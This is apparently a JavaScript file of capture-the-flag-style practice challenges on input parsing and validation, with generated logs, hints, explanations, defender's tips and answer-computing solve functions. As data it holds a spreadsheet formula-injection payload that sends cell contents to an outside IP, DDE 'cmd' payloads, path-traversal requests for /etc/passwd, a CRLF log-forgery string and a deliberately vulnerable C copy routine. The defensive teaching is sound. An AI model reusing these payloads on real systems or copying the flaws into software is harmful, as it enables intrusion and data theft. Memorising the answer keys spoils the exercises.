// Practice for the Parsing, Cleaning & Validation track. See ./index.js for the format.
import { norm } from "../flags.js";

const FLAG = /BREACH\{[^}]+\}/;
const two = (n) => String(n).padStart(2, "0");
const text = (name, note, data) => ({ name, kind: "text", note, data });
const log = (name, note, data) => ({ name, kind: "log", note, data });
const code = (name, label, note, data) => ({ name, kind: "code", label, note, data });
const file = (env, name) => env.files.find((f) => f.name === name).data;
const clock = (ctx, start) => { let s = start; return () => { s += ctx.int(3, 50); return `${two(Math.floor(s / 3600))}:${two(Math.floor(s / 60) % 60)}:${two(s % 60)}`; }; };
const pct = (s, every) => [...s].map((c) => (!every && /[a-z0-9]/i.test(c) ? c : "%" + c.charCodeAt(0).toString(16).padStart(2, "0"))).join("");
/** Minimal CSV row reader: handles quoted cells and doubled quotes. */
const csvRow = (line) => [...line.matchAll(/(?:^|,)(?:"((?:[^"]|"")*)"|([^,]*))/g)].map((m) => (m[1] !== undefined ? m[1].replace(/""/g, '"') : m[2]));

export default [
  { id: "x-parse-regex-order", after: "parse-regex", title: "One Real Order ID", objective: "Exactly one line in this log has a correctly formatted order ID: ORD-, two capital letters, then six digits, and nothing else. Isolate it and submit the flag on that line.",
    workspace: { type: "files" },
    setup(ctx) {
      const L = () => String.fromCharCode(65 + ctx.int(0, 25)), d = (n) => Array.from({ length: n }, () => ctx.int(0, 9)).join("");
      const bad = [() => `ORD-${L()}${d(6)}`, () => `ORD-${L()}${L()}${d(5)}`, () => `ORD-${L()}${L()}${d(7)}`, () => `ORD-${(L() + L()).toLowerCase()}${d(6)}`, () => `ORD_${L()}${L()}${d(6)}`, () => `ORD-${L()}${L()}${d(3)}O${d(2)}`, () => `ORD-${L()}${L()}${L()}${d(5)}`, () => `ORDER-${L()}${L()}${d(6)}`, () => `ORD-${L()}${ctx.int(0, 9)}${d(6)}`];
      const n = 64, target = ctx.int(10, n - 6), at = clock(ctx, 8 * 3600), lines = [];
      for (let i = 0; i < n; i++) lines.push(`2026-11-07 ${at()} refund order=${i === target ? `ORD-${L()}${L()}${d(6)}` : ctx.pick(bad)()} ref=${i === target ? ctx.flag : `BREACH{practice_parse_regex_order_${ctx.hex(6)}}`}`);
      return { files: [log("refunds.log", "Refund requests. Most order IDs were typed by hand and are malformed.", lines.join("\n"))] };
    },
    hints: ["Describe the shape piece by piece: the literal `ORD-`, then `[A-Z]{2}`, then `\\d{6}`.", "The ID must end where the six digits end. In this log a space follows it, so add `\\s` (or a word boundary `\\b`) after `\\d{6}`.", "`order=ORD-[A-Z]{2}\\d{6}\\s` in the file viewer's filter leaves one line."],
    explain: "The pattern is `ORD-[A-Z]{2}\\d{6}` followed by something that marks the end, such as `\\s`. Without that last part, an ID with seven digits still matches, because its first six do. The decoys each break one rule: one letter, three letters, lower case, five or seven digits, an underscore, a letter O among the digits.\n\n**Defender's point:** a validator has to describe the whole value, start to end. A pattern that matches a correct-looking *part* of a wrong value accepts the wrong value.",
    solve: (env) => file(env, "refunds.log").split("\n").find((l) => /order=ORD-[A-Z]{2}\d{6}\s/.test(l)).match(FLAG)[0] },
  { id: "x-parse-regex-uuid", after: "parse-regex", title: "Count the Real UUIDs", objective: "Each line carries a request ID that is supposed to be a UUID: lowercase hex in groups of 8-4-4-4-12, separated by hyphens. Submit how many lines have a well-formed one.",
    answerLabel: "Well-formed IDs", answerPlaceholder: "a number",
    workspace: { type: "files" },
    setup(ctx) {
      const h = (n) => ctx.hex(n), good = () => `${h(8)}-${h(4)}-${h(4)}-${h(4)}-${h(12)}`;
      const bad = [() => `${h(8)}-${h(4)}-${h(4)}-${h(4)}-${h(11)}`, () => `${h(8)}-${h(4)}-${h(4)}-${h(4)}-${h(13)}`, () => `${h(8)}${h(4)}-${h(4)}-${h(4)}-${h(12)}`, () => `${h(7)}g-${h(4)}-${h(4)}-${h(4)}-${h(12)}`, () => `${h(8)}-${h(4)}-${h(4)}-${h(3)}z-${h(12)}`, () => `${h(8)}_${h(4)}_${h(4)}_${h(4)}_${h(12)}`, () => `${h(8)}-${h(4)}-${h(4)}-${h(12)}`, () => `${h(9)}-${h(4)}-${h(4)}-${h(4)}-${h(12)}`];
      const n = 40, nGood = ctx.int(11, 19), pick = new Set(ctx.shuffle(Array.from({ length: n }, (_, i) => i)).slice(0, nGood)), at = clock(ctx, 14 * 3600);
      return { _n: nGood, files: [log("gateway.log", "API gateway log. request_id is copied from a client header, unchecked.", Array.from({ length: n }, (_, i) => `2026-11-07 ${at()} request_id=${pick.has(i) ? good() : ctx.pick(bad)()} status=${ctx.pick([200, 200, 200, 204, 404])}`).join("\n"))] };
    },
    check: (input, ctx, env) => norm.num(input) === env._n,
    hints: ["Write one pattern for the whole ID: `[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}`.", "Pin both ends, or a 13-character last group will still match: put `request_id=` in front and `\\s` after.", "The file viewer's filter shows how many lines match."],
    explain: "A full pattern is `request_id=[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}\\s`. The two ends matter: without them, an ID with a 9-character first group or a 13-character last group still contains a valid-looking UUID. The filter's match count is the answer.\n\n**Defender's point:** identifiers that come from clients end up in logs, file paths and database queries. Validate their exact shape at the edge and reject the rest.",
    solve: (env) => String(file(env, "gateway.log").split("\n").filter((l) => /request_id=[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}\s/.test(l)).length) },
  { id: "x-parse-anchors-email", after: "parse-anchors", title: "Staff Only, Supposedly", objective: "A signup form is meant to accept only company email addresses, and checks them with a regex. One logged signup is from outside the company and still passed. Submit its signup ID.",
    answerLabel: "Signup ID", answerPlaceholder: "e.g. S-104",
    workspace: { type: "files" },
    setup(ctx) {
      const evil = ctx.pick(["attacker.net", "mail-relay.io", "acct-verify.co", "evil-cdn.org"]);
      const rows = ctx.shuffle([["ana.k@corp.example", false], ["dev.ops@corp.example", false], [`it.support@corp.example.${evil}`, true], [`eve@${evil}`, false], ["admin@corp-example.com", false], ["root@example.corp", false], ["priya@corp.example", false], [`billing@corpexample.${evil}`, false]]);
      const base = ctx.int(100, 140), id = (i) => `S-${base + i * 3}`;
      const py = String.raw`import re

ALLOWED = r"[a-z.]+@corp\.example"

def may_register(email):
    # staff only: the address must be at corp.example
    return re.search(ALLOWED, email) is not None
`;
      return { _id: id(rows.findIndex((r) => r[1])).toLowerCase(), files: [code("signup.py", "PY", "The check the signup form runs.", py), text("signups.txt", "Today's signup attempts. Work out which ones the check accepts.", rows.map((r, i) => `${id(i)}  ${r[0]}`).join("\n"))] };
    },
    check: (input, ctx, env) => { const v = norm.text(input).replace(/\s+/g, ""); return v === env._id || "s-" + v.replace(/^s-?/, "") === env._id; },
    hints: ["`re.search` finds the pattern anywhere in the string. Nothing says the address has to *end* at `corp.example`.", "Which address contains `something@corp.example` and then keeps going?"],
    explain: "The pattern has no `^` and no `$`, and `re.search` looks anywhere, so any address that merely *contains* `name@corp.example` passes. One signup does: its domain continues after `corp.example` and really ends in a domain the attacker owns. The fix is `^[a-z.]+@corp\\.example$` (or `re.fullmatch`).\n\n**Defender's point:** allow-lists must be anchored at both ends. For email, also remember that passing a regex proves nothing about ownership: send a confirmation link.",
    solve: (env) => { const l = file(env, "signups.txt").split("\n").find((x) => { const e = x.split(/\s+/)[1]; return /[a-z.]+@corp\.example/.test(e) && !/^[a-z.]+@corp\.example$/.test(e); }); return l.split(/\s+/)[0]; } },
  { id: "x-parse-canonical-double", after: "parse-canonical", title: "Encoded Twice, Checked Once", objective: "A download endpoint blocks ../ and its encoded form, yet one traversal request returned 200. Find it, decode it fully, and submit the flag in the path it really asked for.",
    workspace: { type: "files" },
    setup(ctx) {
      const atk = "203.0.113." + ctx.int(2, 250), at = clock(ctx, 9 * 3600), lines = [];
      const add = (ip, f, status, size) => lines.push(`${ip} - - [07/Nov/2026:${at()} +0000] "GET /download?file=${f} HTTP/1.1" ${status} ${size}`);
      const normal = () => add("10.2.0." + ctx.int(10, 90), ctx.pick(["report_q3.pdf", "invoice_1042.pdf", "handbook.pdf", "logo.png", "pricing.csv", "minutes_oct.docx"]), 200, ctx.int(9000, 400000));
      for (let i = 0, n = ctx.int(5, 9); i < n; i++) normal();
      add(atk, "../../etc/passwd", 403, 153); normal();
      add(atk, pct("../../etc/passwd"), 403, 153); normal(); normal();
      add(atk, pct(pct(`../../srv/keys/${ctx.flag}`)), 200, 1679);
      for (let i = 0, n = ctx.int(3, 6); i < n; i++) normal();
      return { files: [log("access.log", "Web server access log for the download endpoint.", lines.join("\n"))] };
    },
    hints: ["One source IP made three attempts. Two got 403. Look at the one that got 200.", "`%25` is the encoding of the percent sign itself, so `%252e` decodes to `%2e`, which decodes again to `.`.", "URL-decode the file= value twice in the Toolkit."],
    explain: "The attacker tried `../` in the clear (blocked), then percent-encoded (blocked), then percent-encoded *twice* (allowed). The filter decoded once, saw harmless-looking `%2e%2e%2f`, and passed it on; a later layer decoded again and got `../`. Decoding the `file=` value twice shows the real path, with the flag in it.\n\n**Defender's point:** decode input completely, to its canonical form, *before* you validate it, and validate what the file system will actually open: resolve the path and check that it is still inside the allowed folder.",
    solve: (env) => { for (const l of file(env, "access.log").split("\n").filter((x) => / 200 /.test(x))) { const v = decodeURIComponent(decodeURIComponent(l.match(/file=(\S+)/)[1])); if (v.includes("../")) return v.match(FLAG)[0]; } return ""; } },
  { id: "x-parse-crlf-user", after: "parse-crlf", title: "Who Does the Forgery Say Logged In", objective: "One request in this access log smuggles a line break into the username, so that the application's own log would show a login that never happened. Submit the username the forged entry claims logged in.",
    answerLabel: "Forged username", answerPlaceholder: "a username",
    workspace: { type: "files" },
    setup(ctx) {
      const atk = "203.0.113." + ctx.int(2, 250), who = ctx.pick(["root", "dbadmin", "svc_deploy", "backup_op", "sysop", "auditor"]), at = clock(ctx, 10 * 3600), lines = [];
      const users = ["ana", "ben", "chloe", "dev", "elif", "farid", "grace", "hugo", "ines", "jonas"];
      const normal = () => lines.push(`10.1.4.${ctx.int(10, 99)} [2026-11-07 ${at()}] "POST /login?user=${ctx.pick(users)} HTTP/1.1" ${ctx.rng() > 0.2 ? 302 : 401}`);
      for (let i = 0, n = ctx.int(8, 14); i < n; i++) normal();
      lines.push(`${atk} [2026-11-07 ${at()}] "POST /login?user=${pct(`guest\r\n2026-11-07 10:${two(ctx.int(10, 59))}:${two(ctx.int(0, 59))} INFO [auth] login ok for user "${who}" from 10.1.4.7`)} HTTP/1.1" 401`);
      for (let i = 0, n = ctx.int(4, 8); i < n; i++) normal();
      return { _who: who, files: [log("access.log", "Web access log. The application writes each attempted username into its own auth log, unescaped.", lines.join("\n"))] };
    },
    check: (input, ctx, env) => norm.text(input) === env._who,
    hints: ["A line break on the wire is CR LF. URL-encoded, that is `%0d%0a`. Search for it.", "URL-decode that request's user= value. Everything after the line break is the entry the attacker wants the log to show."],
    explain: "One request has `%0d%0a` in its `user=` value. Decoded, the value is `guest`, a line break, and then a complete, correctly formatted log line saying a privileged account logged in from an internal address. An application that writes the username into its log as-is produces two lines, and the second is a lie.\n\n**Defender's point:** strip or escape CR and LF (and other control characters) before writing user input to a log, or log in a structured format such as JSON where a value can't start a new record.",
    solve: (env) => decodeURIComponent(file(env, "access.log").split("\n").find((l) => /%0d%0a/i.test(l)).match(/user=(\S+)/)[1]).match(/login ok for user "([^"]+)"/)[1] },
  { id: "x-parse-csv-prefix", after: "parse-csv", title: "Not Only the Equals Sign", objective: "This CSV export will be opened in a spreadsheet. One cell would be run as a formula even though it doesn't start with =. Submit that row's ticket ID.",
    answerLabel: "Ticket ID", answerPlaceholder: "e.g. T-1234",
    workspace: { type: "files" },
    setup(ctx) {
      const evil = ctx.pick([`"+HYPERLINK(""http://203.0.113.${ctx.int(2, 250)}/t?d=""&A2,""Open ticket"")"`, `"@SUM(1+1)*cmd|' /C calc'!A0"`, `"-2+3+cmd|' /C calc'!A0"`]);
      const comments = ctx.shuffle(["Parcel arrived damaged", '"Great help, thanks - 5 stars"', "Please call me back", '"Paid twice, refund one"', "Wrong colour sent (ordered blue)", '"Rating: 4/5, slow delivery"', "Need an invoice copy", "Email me @ work address", '"She said ""fine"" and hung up"', "Total = 59.90 on my statement", "App logs me out + loses my basket"]);
      const names = ctx.shuffle(['"Lee, Sam"', "Priya N", '"O\'Brien, Kate"', "Jonas W", "Maya R", "Omar T", "Ines D", "Hugo P", "Noor A", "Liam C", "Tess V", "Rosa M"]);
      const k = ctx.int(2, comments.length - 2), all = [...comments.slice(0, k), evil, ...comments.slice(k)];
      let n = ctx.int(1000, 1400);
      const ids = all.map(() => { n += ctx.int(3, 40); return "T-" + n; });
      return { _id: ids[k].toLowerCase(), files: [text("tickets.csv", "Weekly export for managers. Columns: ticket_id, customer, comment.", ["ticket_id,customer,comment", ...all.map((c, i) => `${ids[i]},${names[i]},${c}`)].join("\n"))] };
    },
    check: (input, ctx, env) => { const v = norm.text(input).replace(/\s+/g, ""); return v === env._id || "t-" + v.replace(/^t-?/, "") === env._id; },
    hints: ["Spreadsheets treat a cell as a formula when it *begins* with `=`, `+`, `-` or `@`.", "A character in the middle of a comment is harmless. Look only at the first character of each comment (after any opening quote)."],
    explain: "A spreadsheet runs a cell as a formula if its first character is `=`, `+`, `-` or `@`. Several comments contain those characters somewhere inside, which is harmless; exactly one *starts* with one. Opened in a spreadsheet, that cell could fetch a remote URL with other cells' contents, or start a program.\n\n**Defender's point:** when exporting user-supplied text to CSV, prefix any cell that begins with `=`, `+`, `-` or `@` (also tab and carriage return) with a single quote, in addition to normal CSV quoting.",
    solve: (env) => file(env, "tickets.csv").split("\n").slice(1).map(csvRow).find((r) => /^[=+\-@]/.test(r[2]))[0] },
  { id: "x-parse-unicode-domain", after: "parse-unicode", title: "The Bank That Isn't", objective: "A mail gateway log lists sender addresses. Two messages appear to come from northwind-bank.example, but one of those domains contains a lookalike character from another alphabet. Submit that message's ID number.",
    answerLabel: "Message ID", answerPlaceholder: "a number",
    workspace: { type: "files" },
    setup(ctx) {
      const senders = ctx.shuffle(["newsletter@gardenweekly.example", "noreply@parcel-track.example", "hr@corp.example", "réservations@café-lumière.example", "it-helpdesk@corp.example", "invoices@stadtwerke-münchen.example", "team@calendar-sync.example", "alerts@status-page.example", "sales@officesupply.example", "no-reply@travel-desk.example"]);
      const pair = ctx.shuffle(["statements@northwind-bank.example", "security@nоrthwind-bank.example"]);
      senders.splice(ctx.int(1, 4), 0, pair[0]); senders.splice(ctx.int(6, 10), 0, pair[1]);
      let id = 2000 + ctx.int(1, 60), evil = 0;
      const at = clock(ctx, 7 * 3600), lines = senders.map((s) => { id += ctx.int(1, 9); if (/о/.test(s)) evil = id; return `${at()} M-${id} from=<${s}> status=delivered`; });
      return { _id: evil, files: [text("mail.log", "Inbound mail, one line per message. Copy a domain into Toolkit → text to hex if two look the same.", lines.join("\n"))] };
    },
    check: (input, ctx, env) => norm.num(String(input).replace(/^m-?/i, "")) === env._id,
    hints: ["Accented letters in a domain are not automatically bad: some real domains have them. The problem is a letter from a *different alphabet* that looks like a Latin one.", "Compare the two northwind-bank addresses byte by byte. Latin `o` is one byte (6f); the Cyrillic lookalike is two (d0 be)."],
    explain: "The two `northwind-bank` domains look identical, but converting them to hex shows one `o` is `6f` (Latin) and the other is `d0 be` (Cyrillic о). That is a homograph: a different domain that the attacker registered. The French and German senders also contain non-ASCII letters, and they are legitimate, which is why \"contains non-ASCII\" is not the right test; *mixing scripts inside one label* is.\n\n**Defender's point:** mail and web filters should flag mixed-script domains and show them in punycode (`xn--…`), where the difference is obvious.",
    solve: (env) => file(env, "mail.log").split("\n").find((l) => /[Ѐ-ӿ]/.test(l)).match(/M-(\d+)/)[1] },
  { id: "x-parse-redos-list", after: "parse-redos", title: "Find the Slow One Again", objective: "Five more validators. One of them can be made to run for minutes by a short input. Submit its letter.",
    answerLabel: "Pattern letter", answerPlaceholder: "A to E",
    workspace: { type: "files" },
    setup(ctx) {
      const pats = ctx.shuffle([["hex colour", String.raw`^#[0-9a-f]{6}$`, false], ["ticket code", String.raw`^[A-Z]{3}-\d{4}$`, false], ["list of order ids", String.raw`^(\d+,?)+$`, true], ["thousands", String.raw`^\d{1,3}(,\d{3})*$`, false], ["email", String.raw`^[a-z0-9._-]{1,64}@[a-z0-9.-]{1,255}$`, false]]);
      return { _l: "abcde"[pats.findIndex((p) => p[2])], files: [text("validators.txt", "Input validators from one API. Each runs on every request.", pats.map((p, i) => `${"ABCDE"[i]}  ${p[0].padEnd(18)} ${p[1]}`).join("\n"))] };
    },
    check: (input, ctx, env) => norm.text(input).replace(/^(pattern|line|option)\s*/, "").replace(/[^a-z0-9]/g, "") === env._l,
    hints: ["The danger sign is a repeated group whose contents can also repeat: a quantifier inside a group that itself has `+` or `*`.", "A group repeated with `*` is fine when what's inside has a fixed length, like `(,\\d{3})*`."],
    explain: "The vulnerable one is `^(\\d+,?)+$`: `\\d+` repeats inside a group that repeats, and the comma is optional, so a long run of digits can be split between the inner and outer loop in exponentially many ways. Give it thirty digits followed by a letter and the engine tries them all before failing. `(,\\d{3})*` looks similar but is safe, because each repetition must consume exactly a comma and three digits: there is only one way to match.\n\n**Defender's point:** avoid nested quantifiers, cap input length before matching, and prefer a regex engine with linear-time guarantees (RE2, Rust's regex) for anything that sees untrusted input.",
    solve: (env) => file(env, "validators.txt").split("\n").find((l) => /\([^)]*[+*][^)]*\)[+*]/.test(l))[0] },
  { id: "x-parse-signed-short", after: "parse-signed", level: 4, title: "Sixteen Bits This Time", objective: "This parser stores the length header in a 16-bit signed short, checks it against a maximum, then copies that many bytes. The request sends a negative length. Work out the size memcpy actually receives and submit it.",
    answerLabel: "Size passed to memcpy", answerPlaceholder: "a number",
    workspace: { type: "files" },
    setup(ctx) {
      const n = ctx.int(2, 250);
      const c = String.raw`#include <stdlib.h>
#include <string.h>

#define MAX_LEN 256

/* header_value is the text of the X-Chunk-Size header, e.g. "128" */
int store_chunk(const char *header_value, const char *data)
{
    char buf[MAX_LEN];
    short len = (short)atoi(header_value);   /* text -> 16-bit signed */

    if (len > MAX_LEN) {                     /* too big? reject */
        return -1;
    }

    unsigned short copy_len = len;           /* signed -> 16-bit unsigned */
    memcpy(buf, data, copy_len);
    return save(buf, copy_len);
}
`;
      return { _v: 65536 - n, files: [code("chunk.c", "C", "The upload handler. Note the types: short and unsigned short are 16 bits.", c), text("request.txt", "The request that crashed the service.", `POST /chunk HTTP/1.1\nHost: files.internal.example\nContent-Type: application/octet-stream\nX-Chunk-Size: -${n}\n\n(binary data)`)] };
    },
    check: (input, ctx, env) => norm.num(input) === env._v,
    hints: ["A negative number passes `len > MAX_LEN` easily: it is smaller than 256.", "Converting a negative 16-bit value to unsigned adds 65536 (2 to the power 16) to it."],
    explain: "The header value is negative, so the check `len > MAX_LEN` is false and the request is accepted. Assigning the negative `short` to an `unsigned short` reinterprets the same 16 bits as a positive number: the value plus 65536. `memcpy` then copies tens of thousands of bytes into a 256-byte buffer.\n\n**Defender's point:** reject negative lengths explicitly, or parse into an unsigned type with a range check (`strtoul`, then compare with the maximum). Compiler warnings such as `-Wconversion` and `-Wsign-conversion` point at exactly this line.",
    solve: (env) => String(65536 - Number(file(env, "request.txt").match(/X-Chunk-Size: -(\d+)/)[1])) },
];
